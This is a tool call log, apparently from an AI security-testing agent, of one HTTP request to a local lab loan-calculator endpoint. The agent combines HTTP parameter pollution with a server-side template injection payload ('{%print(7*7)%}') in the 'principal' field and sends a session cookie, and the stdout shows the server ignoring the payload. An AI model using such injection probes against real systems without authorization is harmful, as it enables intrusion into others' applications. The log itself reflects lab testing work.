# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-20
- **Identifier**: hpp_principal_test_get
- **Call ID**: 3JDYy5V7wyoLQPWWOTUKHMCksLP

## Parameters

Parameter generation took **8.45s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "hpp_principal_test_get",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "query-params": "principal={%print(7*7)%}&principal=10000&payment=212.47&term=60",
    "redirect-times": 0,
    "timeout": 10,
    "keyword": "loan_principal",
    "https": "auto",
    "show-request": "no"
  },
  "call_expectations": "~5s; if output 49 means HPP takes first value (SSTI still works); if output 10000 means takes last value; if 400 means filter checks all values"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: loan_principal
method: GET
query-params: principal={%print(7*7)%}&principal=10000&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (299 bytes):
GET /total_loan_payments?principal=10000&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 165ns, connect: 216.794µs, server: 8.737262ms, total: 9.945289ms
[info] response: HTTP/1.1 200 OK (body size: 136)
[info] response packet [size:379] saved to /home/djx/yakit-projects/temp/http-response-2257978702.txt
[info] response packet (379 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 07:16:16 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 136


        { "loan_principal": "10000" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
[info] searching keyword pattern: loan_principal
[info] keyword match:
   9 | Content-Length: 136
  10 | 
  11 | 
  12 >         { "loan_principal": "10000" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
                   ^~~~~~~~~~~~~~~                                                                                                   
  13 |         

``````````

## STDERR

(empty)
